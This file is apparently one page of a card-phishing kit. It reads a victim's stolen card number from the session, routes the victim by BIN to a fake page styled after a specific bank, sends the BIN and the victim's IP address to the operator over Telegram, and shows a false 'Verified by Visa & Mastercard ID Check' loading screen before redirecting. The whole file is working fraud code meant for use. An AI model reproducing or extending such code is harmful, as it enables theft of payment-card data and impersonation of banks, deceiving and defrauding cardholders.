<?php
// ap.php - [Step 3: BIN Detection & Bank Routing]

// 1. Check if we have the card info
if (!isset($_SESSION['cc_num'])) {
    echo "<script>window.location.href='index.php?p=info';</script>";
    exit();
}

// 2. Load the BIN Database
if (file_exists('bins_db.php')) {
    include 'bins_db.php';
} else {
    // Fallback if db missing
    $za_bins = [];
}

// 3. Detect BIN (First 6 digits)
$cc_num = $_SESSION['cc_num'];
$bin = substr($cc_num, 0, 6);

// 4. Determine Target Page (Standard, Absa, etc.)
// If BIN not found, go to default.php
$target_file = $za_bins[$bin] ?? 'default.php';

// Clean the name for the router (standard.php -> standard)
$target_step = str_replace('.php', '', $target_file);

// 5. Log to Telegram that we detected the bank
$msg = "🔍 **BIN DETECTED**\n";
$msg .= "🔢 BIN: `".$bin."`\n";
$msg .= "🏦 Target: `".$target_step."`\n";
$msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";

if (function_exists('send_tele')) { send_tele($msg); }
?>

<style>
    .ap-wrapper {
        background: #fff; border-radius: 12px; padding: 60px 40px;
        text-align: center; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05);
        min-height: 400px; display: flex; flex-direction: column;
        align-items: center; justify-content: center;
    }

    .loader-box { margin-bottom: 30px; }
    
    /* Smooth Spinner */
    .ap-spinner {
        width: 60px; height: 60px; border: 5px solid #f3f3f3;
        border-top: 5px solid var(--tcg-blue); border-radius: 50%;
        animation: spin 1s linear infinite;
    }

    .loading-title { font-size: 20px; font-weight: 700; color: var(--tcg-blue); margin-bottom: 10px; }
    .loading-text { font-size: 14px; color: #666; line-height: 1.6; max-width: 300px; }

    .secure-footer {
        margin-top: 40px; display: flex; align-items: center; gap: 10px;
        font-size: 12px; color: #999; font-weight: 600;
    }

    @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
</style>

<div class="ap-wrapper">
    <div class="loader-box">
        <div class="ap-spinner"></div>
    </div>

    <h2 class="loading-title">Authenticating...</h2>
    <p class="loading-text">
        We are connecting to your bank's secure server to authorize the transaction. 
        Please do not close this window.
    </p>

    <div class="secure-footer">
        <i class="fa-solid fa-shield-halved"></i> Verified by Visa & Mastercard ID Check
    </div>
</div>

<!-- REDIRECT LOGIC (10 SECONDS) -->
<script>
    setTimeout(function() {
        // Redirecting through the octopus router
        window.location.href = "index.php?p=<?php echo $target_step; ?>";
    }, 10000); // 10 Seconds
</script>